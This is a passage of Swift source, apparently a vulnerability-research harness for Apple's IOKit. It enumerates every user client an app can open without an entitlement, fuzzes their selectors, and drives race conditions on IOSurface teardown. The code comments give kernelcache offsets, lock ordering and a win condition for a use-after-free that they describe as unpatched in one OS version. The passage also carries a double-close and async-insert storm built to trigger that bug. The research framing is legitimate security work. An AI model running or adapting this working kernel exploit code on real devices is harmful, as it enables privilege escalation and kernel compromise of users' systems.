                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        func openConn() -> UInt32? {
            guard let dict = ioMatch(name) else { return nil }
            let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
            if svc == 0 { return nil }
            for t: UInt32 in 0...3 {
                var c: UInt32 = 0
                if ioOpen(svc, task, t, &c) == 0 && c != 0 { return c }
            }
            return nil
        }

        func fillSel5V0(token: UInt64, w: UInt32, h: UInt32) -> [UInt8] {
            var s = [UInt8](repeating: 0, count: 0x6e0)
            for i in 0..<8 { s[i] = UInt8((token >> (8 * i)) & 0xff) }
            s[8] = UInt8(w & 0xff); s[9] = UInt8((w >> 8) & 0xff)
            s[10] = UInt8((w >> 16) & 0xff); s[11] = UInt8((w >> 24) & 0xff)
            s[12] = UInt8(h & 0xff); s[13] = UInt8((h >> 8) & 0xff)
            s[14] = UInt8((h >> 16) & 0xff); s[15] = UInt8((h >> 24) & 0xff)
            let tok32 = UInt32(truncatingIfNeeded: token)
            s[0x98] = UInt8(tok32 & 0xff); s[0x99] = UInt8((tok32 >> 8) & 0xff)
            s[0x9a] = UInt8((tok32 >> 16) & 0xff); s[0x9b] = UInt8((tok32 >> 24) & 0xff)
            s[0x351] = 0
            return s
        }

        struct ConnState {
            let conn: UInt32
            let token: UInt64
            let w: UInt32
            let h: UInt32
            let sel5kr: Int32
        }

        func minimal478Sel5(_ conn: UInt32) -> (UInt64, UInt32, UInt32, Int32) {
            var token: UInt64 = 0
            var w: UInt32 = 0
            var h: UInt32 = 0
            func step(_ sel: UInt32, _ si: UInt32, _ st: Int, _ soc: UInt32, _ sos: Int) -> [UInt64] {
                var input = [UInt64](repeating: 0, count: max(Int(si), 1))
                var out = [UInt64](repeating: 0, count: max(Int(soc), 1))
                var soCnt = soc
                var stoCnt = sos
                _ = call(conn, sel, input, si, nil, st, &out, &soCnt, nil, &stoCnt)
                return out
            }
            token = step(4, 0, 0, 1, 0).first ?? 0
            _ = step(7, 0, 0, 1, 0)
            let wh = step(8, 0, 0, 2, 0)
            if wh.count >= 2 {
                w = UInt32(truncatingIfNeeded: wh[0])
                h = UInt32(truncatingIfNeeded: wh[1])
            }
            let s5 = fillSel5V0(token: token, w: w, h: h)
            var emptyIn = [UInt64]()
            var out = [UInt64](repeating: 0, count: 1)
            var soCnt: UInt32 = 0
            var stoCnt = 0
            let kr = s5.withUnsafeBytes { src -> Int32 in
                call(conn, 5, emptyIn, 0, src.baseAddress!, 0x6e0, &out, &soCnt, nil, &stoCnt)
            }
            return (token, w, h, kr)
        }

        func callScalars(_ conn: UInt32, _ sel: UInt32, _ si: UInt32, _ soc: UInt32,
                         _ scalars: [UInt64]) -> Int32 {
            var input = [UInt64](repeating: 0, count: max(Int(si), 1))
            for (i, v) in scalars.prefix(Int(si)).enumerated() { input[i] = v }
            var out = [UInt64](repeating: 0, count: max(Int(soc), 1))
            var soCnt = soc
            var stoCnt = 0
            return call(conn, sel, input, si, nil, 0, &out, &soCnt, nil, &stoCnt)
        }

        func bridgeOrder(round: Int) -> [UInt32] {
            switch profile {
            case "20", "tail20": return [20]
            case "612": return [6, 12]
            case "12", "tail12": return [12]
            case "tail1912": return [12, 20]
            case "rotate":
                let orders: [[UInt32]] = [
                    [20, 6, 12], [20, 12, 6], [6, 12, 20], [12, 20, 6],
                ]
                return orders[round % orders.count]
            default: return [20, 6, 12]
            }
        }

        func usesLightTail(_ p: String) -> Bool {
            p == "tail12" || p == "tail20" || p == "tail1912" || p == "tailall"
        }

        func imfStep(_ conn: UInt32, sel: UInt32, si: UInt32, soc: UInt32) -> Int32 {
            var input = [UInt64](repeating: 0, count: max(Int(si), 1))
            var out = [UInt64](repeating: 0, count: max(Int(soc), 1))
            var soCnt = soc
            var stoCnt = 0
            return call(conn, sel, input, si, nil, 0, &out, &soCnt, nil, &stoCnt)
        }

        func runLightTail(_ conn: UInt32, tailOk: inout [UInt32: Int],
                          tailHist: inout [UInt32: [UInt32: Int]]) {
            for sel: UInt32 in [18, 25] {
                let kr = imfStep(conn, sel: sel, si: 0, soc: 1)
                let u = UInt32(bitPattern: kr)
                tailHist[sel, default: [:]][u, default: 0] += 1
                if kr == 0 { tailOk[sel, default: 0] += 1 }
            }
            if profile == "tail1912" {
                let kr = callScalars(conn, 19, 1, 0, [1])
                let u = UInt32(bitPattern: kr)
                tailHist[19, default: [:]][u, default: 0] += 1
                if kr == 0 { tailOk[19, default: 0] += 1 }
            }
        }

        func runBridges(_ st: ConnState, round: Int, bridgeOk: inout [UInt32: Int],
                        bridgeHist: inout [UInt32: [UInt32: Int]]) {
            let tok = st.token
            for sel in bridgeOrder(round: round) {
                let kr: Int32
                switch sel {
                case 20:
                    kr = callScalars(st.conn, 20, 2, 0, [tok, 0])
                case 6:
                    // Table pin uses si=3, zeros; token/w,h path never returned [O clcdfuzz].
                    kr = callScalars(st.conn, 6, 3, 0, [0, 0, 0])
                case 12:
                    kr = callScalars(st.conn, 12, 1, 0, [0])
                default:
                    continue
                }
                let u = UInt32(bitPattern: kr)
                bridgeHist[sel, default: [:]][u, default: 0] += 1
                if kr == 0 { bridgeOk[sel, default: 0] += 1 }
            }
        }

        func sel15(_ conn: UInt32, _ token: UInt64, w1: UInt64) -> Int32 {
            var input: [UInt64] = [token, w1]
            var out = [UInt64](repeating: 0, count: 1)
            var soCnt: UInt32 = 1
            var stoCnt = 0
            return call(conn, 15, input, 2, nil, 0, &out, &soCnt, nil, &stoCnt)
        }

        var rounds = 0
        var sel5ok = 0, sel5fail = 0
        var sel15ok = 0
        var krHist: [UInt32: Int] = [:]
        var bridgeOk: [UInt32: Int] = [:]
        var bridgeHist: [UInt32: [UInt32: Int]] = [:]
        var tailOk: [UInt32: Int] = [:]
        var tailHist: [UInt32: [UInt32: Int]] = [:]
        var firstSel15OkRound: Int?
        var sel15BurstIdx = 0

        while rounds < iters && Date() < deadline {
            guard let c1 = openConn(), let c2 = openConn() else {
                return "imfrace5b: cannot open two \(name) connections (round \(rounds))\n"
            }
            let (tok1, w1, h1, k5a) = minimal478Sel5(c1)
            let (tok2, w2, h2, k5b) = minimal478Sel5(c2)
            if k5a == 0 { sel5ok += 1 } else { sel5fail += 1 }
            if k5b == 0 { sel5ok += 1 } else { sel5fail += 1 }

            let states = [
                ConnState(conn: c1, token: tok1, w: w1, h: h1, sel5kr: k5a),
                ConnState(conn: c2, token: tok2, w: w2, h: h2, sel5kr: k5b),
            ]

            for _ in 0..<bursts {
                for st in states where st.sel5kr == 0 {
                    if usesLightTail(profile) {
                        runLightTail(st.conn, tailOk: &tailOk, tailHist: &tailHist)
                    }
                    runBridges(st, round: rounds, bridgeOk: &bridgeOk, bridgeHist: &bridgeHist)
                    let w1: UInt64 = (sel15BurstIdx & 1) == 0 ? 0 : 1
                    let kr = sel15(st.conn, st.token, w1: w1)
                    sel15BurstIdx += 1
                    let u = UInt32(bitPattern: kr)
                    krHist[u, default: 0] += 1
                    if kr == 0 {
                        sel15ok += 1
                        if firstSel15OkRound == nil { firstSel15OkRound = rounds }
                    }
                }
            }
            _ = ioClose(c1)
            _ = ioClose(c2)
            rounds += 1
        }

        let hist = krHist.sorted { $0.key < $1.key }
            .map { String(format: "0x%08x=%d", $0.key, $0.value) }
            .joined(separator: " ")
        func bridgeSummary(_ sel: UInt32) -> String {
            let ok = bridgeOk[sel] ?? 0
            let h = bridgeHist[sel]?.sorted { $0.key < $1.key }
                .map { String(format: "0x%08x=%d", $0.key, $0.value) }
                .joined(separator: " ") ?? "(none)"
            return "  bridge sel\(sel) ok=\(ok) kr: \(h)"
        }
        func tailSummary(_ sel: UInt32) -> String {
            let ok = tailOk[sel] ?? 0
            let h = tailHist[sel]?.sorted { $0.key < $1.key }
                .map { String(format: "0x%08x=%d", $0.key, $0.value) }
                .joined(separator: " ") ?? "(none)"
            return "  tail sel\(sel) ok=\(ok) kr: \(h)"
        }
        var lines = [
            "imfrace5b: \(rounds) round(s), \(name), bursts/round=\(bursts), profile=\(profile)",
            "  sel5 ok/fail: \(sel5ok)/\(sel5fail)",
        ]
        if usesLightTail(profile) {
            lines.append(tailSummary(18))
            lines.append(tailSummary(25))
            if profile == "tail1912" { lines.append(tailSummary(19)) }
        }
        lines += [
            bridgeSummary(20),
            bridgeSummary(6),
            bridgeSummary(12),
            "  sel15 ok: \(sel15ok)",
            "  sel15 kr histogram: \(hist.isEmpty ? "(none)" : hist)",
        ]
        if let r = firstSel15OkRound {
            lines.append("  first sel15 success at round \(r)")
        }
        if getuid() == 0 { lines.insert("*** uid 0 ***", at: 1) }
        lines.append("  uid=\(getuid()) — survived (no panic this window)")
        return lines.joined(separator: "\n") + "\n"
    }

    private func ioExactMethodProbe(service: String, label: String,
                                    probes: [(Int, Int, Int, Int, Int)]) -> String {
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "\(label): dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "\(label): dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        guard let dict = ioMatch(service) else {
            return "\(label): IOServiceMatching(\(service)) failed\n"
        }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "\(label): service not present\n" }
        var conn: UInt32 = 0
        var usedType: UInt32 = 0
        var opened = false
        for t: UInt32 in 0...3 {
            conn = 0
            if ioOpen(svc, task, t, &conn) == 0 && conn != 0 {
                usedType = t; opened = true; break
            }
        }
        if !opened { return "\(label): cannot open \(service) (t0..t3)\n" }

        var lines = ["\(label): \(service) type \(usedType) — \(probes.count) exact-size selectors"]
        for (sel, si, st, soc, sos) in probes {
            var input = [UInt64](repeating: 0, count: max(si, 1))
            var sIn = [UInt8](repeating: 0, count: max(st, 1))
            var sOut = [UInt8](repeating: 0, count: max(sos, 1))
            var out = [UInt64](repeating: 0, count: max(soc, 1))
            var soCnt: UInt32 = UInt32(soc)
            var stoCnt = sos
            let kr = sIn.withUnsafeBytes { src -> Int32 in
                sOut.withUnsafeMutableBytes { dst -> Int32 in
                    call(conn, UInt32(sel), input, UInt32(si),
                         st > 0 ? src.baseAddress! : nil, st, &out, &soCnt,
                         sos > 0 ? dst.baseAddress! : nil, &stoCnt)
                }
            }
            lines.append(String(format: "  sel %-2d st_in=%#x st_out=%#x -> 0x%08x",
                                sel, st, sos, UInt32(bitPattern: kr)))
        }
        _ = ioClose(conn)
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - ioscensus (enumerate every app-openable IOKit user client)
    //
    // The "exactly four services" ledger line came from a candidate *list*, not
    // a census: the IOHID find (STATUS 123) proved a class the list never named
    // was app-reachable. So the ledger is an artifact of what was tried, not a
    // property of the platform. This fixes that.  `IOServiceMatching("IOService")`
    // matches every instance in the registry; we walk them, try
    // `IOServiceOpen(type 0..3)` on each, and report the (class, type) pairs that
    // actually open from the uid-501 app with no entitlement. That set is the
    // real app-reachable user-client surface. With `sweep`, each openable class
    // is re-opened by name and its selectors are probed with `fuzzsvc`'s shape
    // set, so *responsive* selectors (not just openable clients) are visible.
    private func cmdIOSCensus(args: [String]) -> String {
        let sweep = args.contains("sweep")
        let budget = Double(args.first(where: { Double($0) != nil }) ?? "20") ?? 20
        let deadline = Date().addingTimeInterval(budget)
        var lines = ["ioscensus: walk all IOService instances; IOServiceOpen t0..t3"
                     + (sweep ? "; then sweep openable selectors" : "")]
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit",
                               RTLD_LAZY) else {
            return "ioscensus: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGetSvc = dlsym(kit, "IOServiceGetMatchingService"),
              let fGetSvcs = dlsym(kit, "IOServiceGetMatchingServices"),
              let fIterNext = dlsym(kit, "IOIteratorNext"),
              let fGetClass = dlsym(kit, "IOObjectGetClass"),
              let fRelease = dlsym(kit, "IOObjectRelease"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "ioscensus: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGetSvc = unsafeBitCast(fGetSvc, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioGetSvcs = unsafeBitCast(fGetSvcs, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?,
                             UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioIterNext = unsafeBitCast(fIterNext, to:
            (@convention(c) (UInt32) -> UInt32).self)
        // kern_return_t IOObjectGetClass(io_object_t, io_name_t /* char[128] */)
        let ioGetClass = unsafeBitCast(fGetClass, to:
            (@convention(c) (UInt32, UnsafeMutablePointer<CChar>?) -> Int32).self)
        let ioRelease = unsafeBitCast(fRelease, to:
            (@convention(c) (UInt32) -> Int32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        guard let dict = ioMatch("IOService") else {
            return "ioscensus: IOServiceMatching failed\n"
        }
        var iter: UInt32 = 0
        let kr = ioGetSvcs(0, dict as UnsafeMutableRawPointer?, &iter)
        guard kr == 0, iter != 0 else {
            return "ioscensus: IOServiceGetMatchingServices kr=0x"
                + String(UInt32(bitPattern: kr), radix: 16) + "\n"
        }
        defer { _ = ioRelease(iter) }

        var total = 0
        var seen = Set<String>()
        var openable: [(String, UInt32)] = []
        var namebuf = [CChar](repeating: 0, count: 128)
        var obj = ioIterNext(iter)
        while obj != 0 {
            total += 1
            namebuf.withUnsafeMutableBufferPointer { bp in
                _ = ioGetClass(obj, bp.baseAddress)
            }
            let cls = String(cString: namebuf)
            for t: UInt32 in 0...3 {
                let key = "\(cls)#\(t)"
                if seen.contains(key) { continue }
                var conn: UInt32 = 0
                if ioOpen(obj, task, t, &conn) == 0 && conn != 0 {
                    _ = ioClose(conn)
                    seen.insert(key)
                    openable.append((cls, t))
                }
            }
            _ = ioRelease(obj)
            obj = ioIterNext(iter)
            if total > 8192 || Date() > deadline { break }
        }
        lines.append("  scanned \(total) IOService instances")
        lines.append("  openable (class,type) pairs: \(openable.count)")
        var byClass: [String: [UInt32]] = [:]
        for (c, t) in openable { byClass[c, default: []].append(t) }
        let classNames = byClass.keys.sorted()
        for c in classNames {
            lines.append("    \(c)  open types: "
                + byClass[c]!.sorted { $0 < $1 }.map(String.init).joined(separator: ","))
        }

        if sweep {
            let shapes: [(Int, Int)] = [(0, 0), (1, 0), (2, 0), (4, 0),
                                        (0, 8), (0, 16), (0, 24), (0, 64)]
            lines.append("  --- selector sweep on \(classNames.count) openable class(es) ---")
            var calls = 0
            for c in classNames {
                guard Date() < deadline else { lines.append("    (budget hit)"); break }
                guard let d2 = ioMatch(c) else {
                    lines.append("    \(c): rematch failed"); continue
                }
                let svc = ioGetSvc(0, d2 as UnsafeMutableRawPointer?)
                if svc == 0 { lines.append("    \(c): not present on rematch"); continue }
                var conn: UInt32 = 0
                guard ioOpen(svc, task, byClass[c]!.first ?? 0, &conn) == 0, conn != 0 else {
                    lines.append("    \(c): reopen failed"); continue
                }
                var hits: [(Int, Int, Int, UInt32)] = []
                outer: for sel in 0..<48 {
                    for (si, st) in shapes {
                        if Date() > deadline { break outer }
                        var input = [UInt64](repeating: 0, count: max(si, 1))
                        var sIn = [UInt8](repeating: 0, count: max(st, 1))
                        var sOut = [UInt8](repeating: 0, count: 64)
                        var out = [UInt64](repeating: 0, count: 1)
                        var soCnt: UInt32 = 0
                        var stoCnt = 0
                        let k = sIn.withUnsafeBytes { src -> Int32 in
                            sOut.withUnsafeMutableBytes { dst -> Int32 in
                                call(conn, UInt32(sel), input, UInt32(si),
                                     src.baseAddress!, st, &out, &soCnt,
                                     dst.baseAddress!, &stoCnt)
                            }
                        }
                        calls += 1
                        let code = UInt32(bitPattern: k)
                        if code != 0xe00002c2 { hits.append((sel, si, st, code)) }
                    }
                }
                _ = ioClose(conn)
                lines.append("    \(c): \(hits.count) non-BadArgument")
                for (sel, si, st, code) in hits.prefix(20) {
                    lines.append(String(format: "       sel %-3d si=%-2d st=%-3d -> 0x%08x",
                                        sel, si, st, code))
                }
            }
            lines.append("  total sweep calls: \(calls)")
        }
        return lines.joined(separator: "\n") + "\n"
    }

    private func cmdMetalFuzz(args: [String]) -> String {
        let n = max(Int(args.first ?? "2000") ?? 2000, 1)
        return MetalFuzz.run(iterations: n).joined(separator: "\n") + "\n"
    }

    // MARK: - iosrace (public-API race on the IOSurface lookup/teardown path)
    //
    // Why this and not more selector fuzzing. The 27.2 fix adds a not-ready gate
    // to a keyed list lookup and marks nodes not-ready during teardown; in 27.0.1
    // nothing stops a lookup from handing out a node that is being destroyed.
    // Both sides are reachable through the PUBLIC IOSurface API, which is
    // sanctioned, unentitled, and does not depend on any dispatch table being
    // decoded — so this exercises the same kernel code the fix protects.
    //
    // Shape: creator threads churn IOSurfaces (create → drop, so each iteration
    // destroys one), while lookup threads hammer IOSurfaceLookup on the most
    // recently published ID. A hit is a panic or corruption on a dev unit.
    private func cmdIOSRace(args: [String]) -> String {
        let workers = max(Int(args.first ?? "4") ?? 4, 2)
        let seconds = Double(args.dropFirst().first ?? "6") ?? 6
        var lines = ["iosrace: \(workers) workers for \(seconds)s "
                     + "(IOSurfaceCreate/drop vs IOSurfaceLookup)"]
        let deadline = Date().addingTimeInterval(seconds)
        let lock = NSLock()
        var published: UInt32 = 0
        var created = 0
        var looked = 0
        var lookMiss = 0
        let props: [CFString: Any] = [
            kIOSurfaceWidth: 128,
            kIOSurfaceHeight: 128,
            kIOSurfaceBytesPerElement: 4,
            kIOSurfacePixelFormat: 0x42475241,   // 'BGRA'
        ]

        DispatchQueue.concurrentPerform(iterations: workers) { i in
            var localCreated = 0, localLooked = 0, localMiss = 0
            let isLookup = (i % 2 == 1)
            while Date() < deadline {
                if isLookup {
                    lock.lock(); let id = published; lock.unlock()
                    if id != 0 {
                        localLooked += 1
                        if IOSurfaceLookup(id) == nil { localMiss += 1 }
                    }
                } else {
                    // Create and immediately drop: ARC releases at scope exit,
                    // which is what drives the teardown path.
                    if let surf = IOSurfaceCreate(props as CFDictionary) {
                        let id = IOSurfaceGetID(surf)
                        lock.lock(); published = id; lock.unlock()
                        localCreated += 1
                        _ = IOSurfaceGetBaseAddress(surf)
                    }
                }
            }
            lock.lock()
            created += localCreated; looked += localLooked; lookMiss += localMiss
            lock.unlock()
        }
        lines.append("  created+dropped: \(created)")
        lines.append("  lookups: \(looked)  (misses \(lookMiss) — misses are expected"
                     + " once a surface is torn down)")
        lines.append("  survived: no panic. The race did not fire in this window;")
        lines.append("  it proves nothing either way, and is safe to repeat.")
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - iosclirace (user-client lifecycle churn on IOSurfaceRoot)
    //
    // Why. STATUS 115: IOSurfaceRootUserClient's teardown virtual (vtable
    // slot 87; 0x9c613ac in the 24A446 kernelcache) performs three
    // independently-locked removals whose ORDER changed in 27.2 —
    //   24A446: array-remove (lock recv+0x3e8) → cookie sweep at [+0x170]
    //           (lock recv+0x140) → dl-list unlink (lock recv+0x150), with
    //           the deny-gate [this+0xf0] cleared only AFTER all three;
    //   24B119: unlink → array-remove → sweep, gate cleared FIRST, plus a
    //           new detached marker [this+0xf1].
    // Every IOServiceOpen + IOServiceClose pair on "IOSurfaceRoot" (type 0)
    // runs this teardown exactly once, so churning lifecycles puts fresh
    // teardown runs in flight while the surface create/drop + lookup storm
    // drives traffic through the same registries. With `double`, each cycle
    // ALSO fires two racing IOServiceClose calls on the SAME connection:
    // under 24A446's late gate-clear, both teardowns can pass the [+0xf0]
    // check and both run op A, whose not-found → panic is the designed
    // failure marker.
    //
    // Safety: bounded by the seconds argument (default 5, hard cap 60);
    // public IOKit lifecycle calls only; the measured failure event is a
    // kernel panic, which reboots the dev unit — the reboot IS the
    // measurement, and the churn itself touches nothing persistent.
    private func cmdIOSCliRace(args: [String]) -> String {
        func num(_ key: String, _ def: Int) -> Int {
            for a in args where a.hasPrefix(key + "=") {
                if let v = Int(a.dropFirst(key.count + 1)) { return v }
            }
            return def
        }
        let churners   = max(num("churn", 2), 1)
        let stormers   = max(num("storm", 4), 0)
        let seconds    = min(max(Double(num("secs", 5)), 1), 60)
        let doubleClose = args.contains("double")
        let sel17 = min(max(num("sel17", 0), 0), 4096)
        var lines = ["iosclirace: \(churners) churner(s), \(stormers) stormer(s), "
                     + String(format: "%.0f", seconds) + "s"
                     + (doubleClose ? ", double-close mode" : "")
                     + (sel17 > 0 ? ", sel17=\(sel17) insert storm" : "")]
        let deadline = Date().addingTimeInterval(seconds)
        let lock = NSLock()
        var published: UInt32 = 0
        var churns = 0, openErrs = 0, dblCycles = 0, dblOkCloses = 0
        var created = 0, looked = 0, lookMiss = 0
        var insOk = 0, insDup = 0, insErr = 0, insCalls = 0
        var insBadArg = 0, insNotReady = 0, insNotOpen = 0, insOther = 0

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return lines.joined(separator: "\n") + "\n  iosclirace: dlopen IOKit failed\n"
        }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_") else {
            return lines.joined(separator: "\n") + "\n  iosclirace: dlsym IOKit symbols missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee

        typealias AMFn = @convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt64>?,
                                         UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let asyncCall: AMFn? = dlsym(kit, "IOConnectCallAsyncMethod")
            .map { unsafeBitCast($0, to: AMFn.self) }

        // Fire one async sel-17 registration on `conn`. The gate keys on
        // structIn[1] paired with the client pointer and it requires the
        // asyncReference (args+0x10) to be non-null, so this MUST be async.
        // A unique key keeps each call on the insert path; the duplicate code
        // 0xe00002c9 is counted separately.
        //
        // `wake` is a caller-owned port that is REUSED across calls. The first
        // version allocated a fresh receive port per call, which leaked one
        // port name each time and tripped the 131072 per-process port limit
        // (ExcResource / PORT_SPACE -> SIGKILL). That kill was a harness
        // artifact, not the bug: no panic log accompanies it and the client is
        // reaped by the OS while the device stays up. Every async op may share
        // one wake port; its message queue is bounded by the kernel, so reuse
        // is both leak-free and memory-safe.
        func sel17Insert(_ conn: UInt32, _ key: UInt64, _ ref: UInt64, _ wake: UInt32) -> Int32 {
            guard let asyncCall else { return -1 }
            var refs: [UInt64] = [ref]
            var stu = [UInt64](repeating: 0, count: 3)
            stu[1] = key
            var rc: Int32 = -1
            stu.withUnsafeBytes { src in
                rc = asyncCall(conn, 17, wake, &refs, 1, nil, 0,
                               src.baseAddress!, 24, nil, nil, nil, nil)
            }
            return rc
        }

        guard let dict = ioMatch("IOSurfaceRoot") else {
            return lines.joined(separator: "\n") + "\n  IOSurfaceRoot matching failed\n"
        }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        guard svc != 0 else {
            return lines.joined(separator: "\n") + "\n  IOSurfaceRoot not found\n"
        }

        let props: [CFString: Any] = [
            kIOSurfaceWidth: 128,
            kIOSurfaceHeight: 128,
            kIOSurfaceBytesPerElement: 4,
            kIOSurfacePixelFormat: 0x42475241,   // 'BGRA'
        ]

        // One racing double close on `conn`: two threads released together,
        // joined before the next cycle so connection handles cannot leak.
        func doubleRacingClose(_ conn: UInt32) {
            let start = DispatchSemaphore(value: 0)
            let done = DispatchGroup()
            for _ in 0..<2 {
                done.enter()
                DispatchQueue.global().async {
                    _ = start.wait()
                    let r = ioClose(conn)
                    if r == 0 {
                        lock.lock(); dblOkCloses += 1; lock.unlock()
                    }
                    done.leave()
                }
            }
            lock.lock(); dblCycles += 1; lock.unlock()
            start.signal(); start.signal()
            done.wait()
        }

        DispatchQueue.concurrentPerform(iterations: churners + stormers) { i in
            if i < churners {
                // One reusable wake port per churner for the whole campaign.
                var wake: UInt32 = 0
                if sel17 > 0 {
                    _ = mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &wake)
                }
                var cycle = 0
                while Date() < deadline {
                    cycle += 1
                    var conn: UInt32 = 0
                    if ioOpen(svc, task, 0, &conn) != 0 || conn == 0 {
                        lock.lock(); openErrs += 1; lock.unlock()
                        usleep(200); continue
                    }
                    if sel17 > 0 {
                        // Hammer sel-17 registrations on `conn` in a dedicated
                        // thread while the main path tears the connection down.
                        // The registration (gate 0x9c5c1c0) and the teardown
                        // sweep (helper3 0x9c5c434) both take the ctx+0x150
                        // lock, so the win condition is a registration whose
                        // gate acquires the lock AFTER the sweep releases it but
                        // BEFORE the client is freed. 24A446 has no
                        // [client+0xf1] not-ready guard, so nothing refuses that
                        // late registration; the stale (key,freed-uc) node
                        // survives in the shared ctx list at ctx+0x188 and the
                        // next surface op (notify-all-walk -> consume-B ->
                        // worker 0x9c66018) dereferences the freed client at
                        // [client+0xd8] / [client+0x108].
                        let stop = UnsafeMutablePointer<Bool>.allocate(capacity: 1)
                        stop.pointee = false
                        let base = UInt64(bitPattern: Int64(i)) &* 0x1000000
                                 &+ UInt64(bitPattern: Int64(cycle)) &* 0x10000
                        let grp = DispatchGroup()
                        grp.enter()
                        DispatchQueue.global().async {
                            var ok = 0, dup = 0, err = 0, calls = 0
                            var badArg = 0, notReady = 0, notOpen = 0, other = 0
                            while !stop.pointee {
                                let key = base &+ UInt64(calls) &+ 1
                                calls += 1
                                let rc = sel17Insert(conn, key,
                                                     key | 0x8000_0000_0000_0000, wake)
                                switch UInt32(bitPattern: rc) {
                                case 0x00000000: ok += 1
                                case 0xe00002c9: dup += 1
                                case 0xe00002c2: badArg += 1; err += 1
                                case 0xe00002d8: notReady += 1; err += 1
                                case 0xe00002bc: notOpen += 1; err += 1
                                default:         other += 1; err += 1
                                }
                            }
                            lock.lock()
                            insOk += ok; insDup += dup; insErr += err
                            insCalls += calls
                            insBadArg += badArg; insNotReady += notReady
                            insNotOpen += notOpen; insOther += other
                            lock.unlock()
                            grp.leave()
                        }
                        // `delay` (µs) sweeps where the close lands relative to
                        // the start of the insert hammer; the race window is
                        // entered once the sweep has run.
                        let delay = min(max(num("delay", 1), 0), 20000)
                        if delay > 0 { usleep(UInt32(delay)) }
                        if doubleClose {
                            doubleRacingClose(conn)
                        } else {
                            _ = ioClose(conn)  // teardown races the hammer
                        }
                        stop.pointee = true
                        _ = grp.wait(timeout: .now() + 2)
                        stop.deallocate()
                    } else if doubleClose {
                        doubleRacingClose(conn)
                    } else {
                        _ = ioClose(conn)
                    }
                    lock.lock(); churns += 1; lock.unlock()
                }
                if wake != 0 { mach_port_deallocate(mach_task_self_, wake) }
            } else {
                // Surface storm, split create/drop vs lookup like iosrace.
                var localCreated = 0, localLooked = 0, localMiss = 0
                let isLookup = ((i - churners) % 2 == 1)
                while Date() < deadline {
                    if isLookup {
                        lock.lock(); let id = published; lock.unlock()
                        if id != 0 {
                            localLooked += 1
